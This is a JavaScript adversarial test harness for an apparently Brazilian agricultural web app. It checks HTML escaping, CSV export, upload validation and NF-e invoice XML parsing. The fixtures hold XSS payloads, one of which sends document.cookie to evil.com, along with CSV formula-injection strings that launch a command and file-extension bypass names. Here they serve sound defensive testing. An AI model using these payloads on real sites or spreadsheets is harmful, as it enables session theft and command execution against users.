/**
 * Adversarial Security Test Harness for OLHO SPA Phase 1 Remediations
 * 
 * Stress-tests boundary conditions, edge cases, type confusion, CSV formula injection,
 * and malicious XML / DOM payloads.
 */

import fs from 'node:fs';
import path from 'node:path';
import assert from 'node:assert/strict';

// Load modules under test
import { escapeHtml, createElement, createFragment, clearAndAppend, safeText } from '../src/utils/dom.js';
import { escapeCsv, gerarConteudoCSV } from '../src/utils/export.js';
import { validateUploadFile, checkXmlParserError, parseNFeXML, MAX_UPLOAD_SIZE_BYTES } from '../src/utils/validators.js';

let passedTests = 0;
let totalTests = 0;
const findings = [];

function test(name, fn) {
  totalTests++;
  try {
    fn();
    console.log(`  ✓ ${name}`);
    passedTests++;
  } catch (err) {
    console.error(`  ✗ ${name}`);
    console.error(`    ${err.message}`);
    findings.push({ test: name, error: err.message });
    throw err;
  }
}

console.log('\n======================================================');
console.log('🧪 OLHO PHASE 1 EMPIRICAL ADVERSARIAL STRESS TEST');
console.log('======================================================\n');

// ============================================================
// 1. DOM SANITIZATION & SAFE UTILITIES ADVERSARIAL TESTS
// ============================================================
console.log('--- 1. DOM Sanitization & Safe Utilities Adversarial Stress ---');

test('escapeHtml: handles primitive edge cases (null, undefined, 0, false, NaN, Infinity)', () => {
  assert.equal(escapeHtml(null), '');
  assert.equal(escapeHtml(undefined), '');
  assert.equal(escapeHtml(0), '0');
  assert.equal(escapeHtml(-0), '0');
  assert.equal(escapeHtml(false), 'false');
  assert.equal(escapeHtml(true), 'true');
  assert.equal(escapeHtml(NaN), 'NaN');
  assert.equal(escapeHtml(Infinity), 'Infinity');
  assert.equal(escapeHtml(-Infinity), '-Infinity');
  assert.equal(escapeHtml(12345678901234567890n), '12345678901234567890');
});

test('escapeHtml: neutralizes complex and nested XSS payloads', () => {
  const payloads = [
    '<script>alert("XSS")</script>',
    '<img src=x onerror="fetch(\'http://evil.com/steal?\'+document.cookie)">',
    '<<SCRIPT>alert("XSS");//<</SCRIPT>',
    '<svg/onload=alert`1`>',
    '"><script>alert(document.domain)</script>',
    '\' onmouseover=\'alert(1)',
    '&quot;<iframe src="javascript:alert(1)"></iframe>',
    '<a href="javascript:alert(1)">click</a>'
  ];

  payloads.forEach(p => {
    const escaped = escapeHtml(p);
    assert.ok(!escaped.includes('<'), `Unescaped < found in: ${escaped}`);
    assert.ok(!escaped.includes('>'), `Unescaped > found in: ${escaped}`);
    assert.ok(!escaped.includes('"'), `Unescaped " found in: ${escaped}`);
    assert.ok(!escaped.includes("'"), `Unescaped ' found in: ${escaped}`);
  });
});

test('escapeHtml: handles object with overridden toString() securely', () => {
  const maliciousObj = {
    toString() {
      return '<b onmouseover="alert(1)">malicious</b>';
    }
  };
  const escaped = escapeHtml(maliciousObj);
  assert.equal(escaped, '&lt;b onmouseover=&quot;alert(1)&quot;&gt;malicious&lt;/b&gt;');
  assert.ok(!escaped.includes('<'));
});

test('escapeHtml: handles extreme string lengths without memory/regex overflow (100k chars)', () => {
  const longPayload = '<script>alert(1)</script>'.repeat(4000); // 100k chars
  const start = Date.now();
  const escaped = escapeHtml(longPayload);
  const elapsed = Date.now() - start;
  assert.equal(escaped.length, ('&lt;script&gt;alert(1)&lt;/script&gt;').length * 4000);
  assert.ok(elapsed < 1000, `Execution took too long: ${elapsed}ms`);
});

// Setup mock DOM for Node.js test environment if window/document is missing
if (typeof document === 'undefined') {
  class MockNode {
    constructor() { this.childNodes = []; }
    appendChild(child) { this.childNodes.push(child); return child; }
  }
  class MockTextNode extends MockNode {
    constructor(text) { super(); this.nodeType = 3; this.textContent = text; }
  }
  class MockElement extends MockNode {
    constructor(tagName) {
      super();
      this.nodeType = 1;
      this.tagName = tagName.toUpperCase();
      this.attributes = {};
      this.style = {};
      this.dataset = {};
      this.className = '';
      this._textContent = '';
      this.eventListeners = {};
    }
    setAttribute(k, v) { this.attributes[k] = String(v); }
    getAttribute(k) { return this.attributes[k]; }
    addEventListener(name, handler) { this.eventListeners[name] = handler; }
    get textContent() {
      if (this.childNodes.length) {
        return this.childNodes.map(c => c.textContent || '').join('');
      }
      return this._textContent;
    }
    set textContent(v) {
      this.childNodes = [];
      this._textContent = String(v);
    }
    replaceChildren(...nodes) {
      this.childNodes = [...nodes];
    }
  }
  globalThis.document = {
    createElement(tag) { return new MockElement(tag); },
    createTextNode(txt) { return new MockTextNode(txt); },
    createDocumentFragment() { return new MockNode(); }
  };
  globalThis.Node = MockNode;
}

test('createElement: handles boolean attributes, dataset, styles, and listeners', () => {
  let clicked = false;
  const el = createElement('button', {
    id: 'btn-test',
    className: 'btn btn-primario',
    disabled: true,
    hidden: false,
    dataset: { tela: 'relatorios', farmId: 'farm-123' },
    style: { color: 'green', display: 'block' },
    onClick: () => { clicked = true; }
  }, 'Clique Aqui');

  assert.equal(el.attributes['id'], 'btn-test');
  assert.equal(el.className, 'btn btn-primario');
  assert.equal(el.attributes['disabled'], '');
  assert.equal(el.attributes['hidden'], undefined);
  assert.equal(el.dataset.tela, 'relatorios');
  assert.equal(el.dataset.farmId, 'farm-123');
  assert.equal(el.style.color, 'green');
  assert.equal(typeof el.eventListeners['click'], 'function');
  el.eventListeners['click']();
  assert.equal(clicked, true);
});

test('createElement: handles deeply nested children arrays and null/undefined gracefully', () => {
  const el = createElement('div', {},
    'Child 1',
    ['Child 2', ['Child 3', [null, undefined, 'Child 4']]],
    0,
    false
  );

  const texts = el.childNodes.map(c => c.textContent);
  assert.deepEqual(texts, ['Child 1', 'Child 2', 'Child 3', 'Child 4', '0', 'false']);
});

test('createElement: converts raw HTML strings to text nodes without executing', () => {
  const maliciousString = '<img src=x onerror=alert(1)>';
  const el = createElement('span', {}, maliciousString);
  assert.equal(el.childNodes.length, 1);
  assert.equal(el.childNodes[0].nodeType, 3); // Must be a text node
  assert.equal(el.childNodes[0].textContent, maliciousString);
});

test('createElement: securely handles Node, Array, or primitive passed as 2nd argument', () => {
  // String as 2nd argument (omitting empty attributes)
  const el1 = createElement('h2', 'Heading Title');
  assert.equal(el1.childNodes.length, 1);
  assert.equal(el1.childNodes[0].textContent, 'Heading Title');

  // Node as 2nd argument
  const span = document.createElement('span');
  span.textContent = 'inner';
  const el2 = createElement('div', span);
  assert.equal(el2.childNodes.length, 1);
  assert.equal(el2.childNodes[0], span);

  // Array of children as 2nd argument
  const el3 = createElement('div', ['Item A', 'Item B']);
  assert.equal(el3.childNodes.length, 2);
  assert.equal(el3.childNodes[0].textContent, 'Item A');
  assert.equal(el3.childNodes[1].textContent, 'Item B');

  // Number as 2nd argument
  const el4 = createElement('span', 42);
  assert.equal(el4.childNodes.length, 1);
  assert.equal(el4.childNodes[0].textContent, '42');
});

test('clearAndAppend: safely handles null targets, empty children, and node flattening', () => {
  // Should not throw on null target
  assert.doesNotThrow(() => clearAndAppend(null, 'child'));
  assert.doesNotThrow(() => clearAndAppend(undefined, 'child'));

  const container = document.createElement('div');
  container.appendChild(document.createElement('span'));
  assert.equal(container.childNodes.length, 1);

  // Clear container
  clearAndAppend(container);
  assert.equal(container.childNodes.length, 0);

  // Append with deep arrays
  clearAndAppend(container, ['Node 1', [null, 'Node 2']]);
  assert.equal(container.childNodes.length, 2);
  assert.equal(container.childNodes[0].textContent, 'Node 1');
  assert.equal(container.childNodes[1].textContent, 'Node 2');
});

// ============================================================
// 2. CSV EXPORT & FORMULA INJECTION ADVERSARIAL TESTS
// ============================================================
console.log('\n--- 2. CSV Export & Formula Injection Adversarial Stress ---');

test('escapeCsv: neutralizes standard and obfuscated formula triggers', () => {
  const formulaAttacks = [
    '=1+1',
    '+1+1',
    '-1+1',
    '@SUM(A1:B10)',
    '\t=cmd|/C calc!A0',
    '\r+cmd|/C calc!A0',
    '==cmd|/C calc!A0',
    '++1234',
    '--5678',
    '@@test'
  ];

  formulaAttacks.forEach(payload => {
    const escaped = escapeCsv(payload);
    assert.ok(
      escaped.startsWith("'") || escaped.startsWith('"\''),
      `Payload "${payload}" failed formula prefix neutralization: got "${escaped}"`
    );
  });
});

test('escapeCsv: handles null, undefined, numeric and boolean values', () => {
  assert.equal(escapeCsv(null), '');
  assert.equal(escapeCsv(undefined), '');
  assert.equal(escapeCsv(0), '0');
  assert.equal(escapeCsv(1234.56), '1234.56');
  assert.equal(escapeCsv(true), 'true');
  assert.equal(escapeCsv(false), 'false');
  // Negative numbers start with '-', neutralized with single quote
  assert.equal(escapeCsv(-50.25), "'-50.25");
});

test('escapeCsv: handles complex quotes, semicolons, commas, and linebreaks', () => {
  assert.equal(escapeCsv('Agro "Bela Vista" & Cia'), '"Agro ""Bela Vista"" & Cia"');
  assert.equal(escapeCsv('Item 1; Item 2'), '"Item 1; Item 2"');
  assert.equal(escapeCsv('Item 1, Item 2'), '"Item 1, Item 2"');
  assert.equal(escapeCsv('Linha 1\r\nLinha 2'), '"Linha 1\r\nLinha 2"');
  // Formula injection with quotes:
  assert.equal(escapeCsv('="cmd"'), '"\'=""cmd"""');
});

test('gerarConteudoCSV: generates UTF-8 BOM, handles empty matrices and special characters', () => {
  // Non-array input
  assert.equal(gerarConteudoCSV(null), '\ufeff');
  assert.equal(gerarConteudoCSV('string'), '\ufeff');

  // Empty rows
  assert.equal(gerarConteudoCSV([]), '\ufeff');

  // Matrix with Portuguese special characters & formula triggers
  const rows = [
    ['Código', 'Produtor / Fazenda', 'Cidade', 'Valor Total'],
    ['001', 'João da Conceição & Filhos', 'Gurupi — TO', 'R$ 15.400,50'],
    ['002', '=cmd|\'/C calc\'!A0', 'Palmas — TO', '-450.00'],
    ['003', 'Café & Grãos 🌾', 'Araguaína — TO', 1200]
  ];

  const csv = gerarConteudoCSV(rows, ';');
  assert.ok(csv.startsWith('\ufeff'), 'CSV must start with UTF-8 BOM');
  assert.ok(csv.includes('João da Conceição & Filhos'));
  assert.ok(csv.includes('Café & Grãos 🌾'));
  assert.ok(csv.includes(";'=cmd|"), 'Formula payload must be neutralized');
  assert.ok(csv.includes(";'-450.00"), 'Negative amount must be neutralized');
});

// ============================================================
// 3. UPLOAD & XML PARSER VALIDATION ADVERSARIAL TESTS
// ============================================================
console.log('\n--- 3. Upload & XML Parser Adversarial Stress ---');

test('validateUploadFile: handles null, empty, or non-file objects', () => {
  assert.equal(validateUploadFile(null).valid, false);
  assert.equal(validateUploadFile(undefined).valid, false);
  assert.equal(validateUploadFile({}).valid, false);
});

test('validateUploadFile: strict size boundaries (10MB)', () => {
  const exactMax = { name: 'nfe.xml', size: MAX_UPLOAD_SIZE_BYTES, type: 'text/xml' };
  const overByOne = { name: 'nfe.xml', size: MAX_UPLOAD_SIZE_BYTES + 1, type: 'text/xml' };
  const zeroBytes = { name: 'nfe.xml', size: 0, type: 'text/xml' };

  assert.equal(validateUploadFile(exactMax).valid, true);
  assert.equal(validateUploadFile(overByOne).valid, false);
  assert.ok(validateUploadFile(overByOne).error.includes('10MB'));
  assert.equal(validateUploadFile(zeroBytes).valid, true);
});

test('validateUploadFile: extension case insensitivity and bypass attempts', () => {
  // Case insensitivity
  assert.equal(validateUploadFile({ name: 'NOTA.XML', size: 1024, type: 'text/xml' }).valid, true);
  assert.equal(validateUploadFile({ name: 'DOCUMENTO.PDF', size: 1024, type: 'application/pdf' }).valid, true);

  // Bypass attempts
  const bypassAttempts = [
    'exploit.xml.exe',
    'exploit.exe.xml.bat',
    'test.xml.',
    'test.pdf.sh',
    'test',
    'test.svg',
    'test.html',
    'test.php',
    'test.jsp',
    'test.xml.jsp'
  ];

  bypassAttempts.forEach(filename => {
    const res = validateUploadFile({ name: filename, size: 1024, type: '' });
    assert.equal(res.valid, false, `Filename "${filename}" should have been rejected!`);
  });
});

test('validateUploadFile: MIME type mismatch rejection', () => {
  // Disallowed MIME types disguised as XML/PDF
  const spoofedFiles = [
    { name: 'trojan.xml', size: 1024, type: 'application/x-msdownload' },
    { name: 'script.xml', size: 1024, type: 'application/javascript' },
    { name: 'page.xml', size: 1024, type: 'text/html' },
    { name: 'executable.pdf', size: 1024, type: 'application/x-executable' }
  ];

  spoofedFiles.forEach(file => {
    const res = validateUploadFile(file);
    assert.equal(res.valid, false, `File "${file.name}" with MIME "${file.type}" should have been rejected!`);
    assert.ok(res.error.includes('Tipo MIME incompatível'));
  });
});

test('checkXmlParserError: handles null, valid, and malformed XML documents', () => {
  assert.equal(checkXmlParserError(null).hasError, true);
  assert.equal(checkXmlParserError(undefined).hasError, true);

  class MockXmlDoc {
    constructor(errorText) { this.errorText = errorText; }
    querySelector(tag) {
      if (tag === 'parsererror' && this.errorText) {
        return { textContent: this.errorText };
      }
      return null;
    }
  }

  const validDoc = new MockXmlDoc(null);
  const brokenDoc = new MockXmlDoc('XML Parsing Error: mismatched tag. Line: 5');

  assert.equal(checkXmlParserError(validDoc).hasError, false);
  assert.equal(checkXmlParserError(brokenDoc).hasError, true);
  assert.equal(checkXmlParserError(brokenDoc).errorMessage, 'XML Parsing Error: mismatched tag. Line: 5');
});

// Mock minimal DOMParser for Node.js XML parsing tests
class MockDOMParser {
  parseFromString(xmlText, mime) {
    if (xmlText.includes('MALFORMED_XML_PAYLOAD')) {
      return {
        querySelector(tag) {
          if (tag === 'parsererror') return { textContent: 'Mismatched XML tags' };
          return null;
        }
      };
    }

    const matchTag = (tag, text) => {
      const regex = new RegExp(`<${tag}[^>]*>([\\s\\S]*?)<\\/${tag}>`, 'i');
      const m = text.match(regex);
      return m ? m[1].trim() : null;
    };

    const matchAllTags = (tag, text) => {
      const regex = new RegExp(`<${tag}[^>]*>([\\s\\S]*?)<\\/${tag}>`, 'gi');
      const matches = [];
      let m;
      while ((m = regex.exec(text)) !== null) {
        matches.push({ textContent: m[1].trim() });
      }
      return matches;
    };

    return {
      querySelector: (tag) => {
        if (tag === 'parsererror') return null;
        const val = matchTag(tag, xmlText);
        return val !== null ? { textContent: val } : null;
      },
      querySelectorAll: (tag) => matchAllTags(tag, xmlText),
      getElementsByTagNameNS: (ns, tag) => {
        const val = matchTag(tag, xmlText);
        return val !== null ? [{ textContent: val }] : [];
      }
    };
  }
}
globalThis.DOMParser = MockDOMParser;

test('parseNFeXML: rejects empty strings, malformed XML, and non-NF-e documents', () => {
  assert.throws(() => parseNFeXML(''), /vazio/);
  assert.throws(() => parseNFeXML('   '), /vazio/);
  assert.throws(() => parseNFeXML(null), /vazio/);
  assert.throws(() => parseNFeXML('MALFORMED_XML_PAYLOAD'), /Falha no processamento do XML/);
  assert.throws(() => parseNFeXML('<root><other>Documento Qualquer</other></root>'), /XML não reconhecido/);
});

test('parseNFeXML: successfully parses complete Brazilian NF-e XML with Portuguese characters', () => {
  const nfeXml = `
    <nfeProc xmlns="http://www.portalfiscal.inf.br/nfe">
      <NFe>
        <infNFe>
          <ide>
            <nNF>987654</nNF>
            <dhEmi>2026-08-24T14:30:00-03:00</dhEmi>
          </ide>
          <emit>
            <xNome>Cooperativa Agropecuária do Tocantins LTDA</xNome>
          </emit>
          <total>
            <ICMSTot>
              <vNF>45200.75</vNF>
            </ICMSTot>
          </total>
          <det>
            <prod><xProd>Semente de Milho Híbrido</xProd></prod>
          </det>
          <det>
            <prod><xProd>Adubo Fosfatado 50kg</xProd></prod>
          </det>
        </infNFe>
      </NFe>
    </nfeProc>
  `;

  const parsed = parseNFeXML(nfeXml);
  assert.equal(parsed.numero, '987654');
  assert.equal(parsed.data, '2026-08-24');
  assert.equal(parsed.emitente, 'Cooperativa Agropecuária do Tocantins LTDA');
  assert.equal(parsed.valorTotal, 45200.75);
  assert.equal(parsed.descricao, 'Semente de Milho Híbrido, Adubo Fosfatado 50kg');
});

test('parseNFeXML: safely treats embedded XSS payloads in XML fields as text', () => {
  const xssXml = `
    <nfeProc>
      <NFe>
        <infNFe>
          <ide><nNF>112233</nNF></ide>
          <emit><xNome>&lt;script&gt;alert('XSS')&lt;/script&gt;</xNome></emit>
          <total><ICMSTot><vNF>1000.00</vNF></ICMSTot></total>
          <det><prod><xProd>&quot;&gt;&lt;img src=x onerror=alert(1)&gt;</xProd></prod></det>
        </infNFe>
      </NFe>
    </nfeProc>
  `;

  const parsed = parseNFeXML(xssXml);
  assert.equal(parsed.numero, '112233');
  assert.equal(typeof parsed.emitente, 'string');
  assert.equal(typeof parsed.descricao, 'string');
  assert.equal(parsed.valorTotal, 1000);
});

console.log('\n======================================================');
console.log(`🏆 All ${passedTests}/${totalTests} Adversarial Stress Tests PASSED!`);
console.log('======================================================\n');
